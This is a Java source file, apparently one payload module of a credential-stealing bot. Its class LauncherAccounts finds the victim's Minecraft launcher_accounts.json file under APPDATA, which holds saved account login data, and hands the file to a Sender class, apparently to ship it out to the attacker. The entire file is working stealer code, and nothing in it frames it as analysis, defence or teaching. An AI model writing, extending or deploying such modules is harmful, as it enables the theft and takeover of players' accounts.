package botutil.payload.impl;

import botutil.payload.Payload;
import botutil.payload.Sender;
import botutil.util.FileUtil;

import java.io.File;
import java.util.Optional;

public final class LauncherAccounts implements Payload
{
    @Override
    public void execute()
    {
        Optional<File> file = FileUtil.getFile(System.getenv("APPDATA") + "\\.minecraft\\" + "launcher_accounts.json");
        file.ifPresent(Sender::send);
    }
}
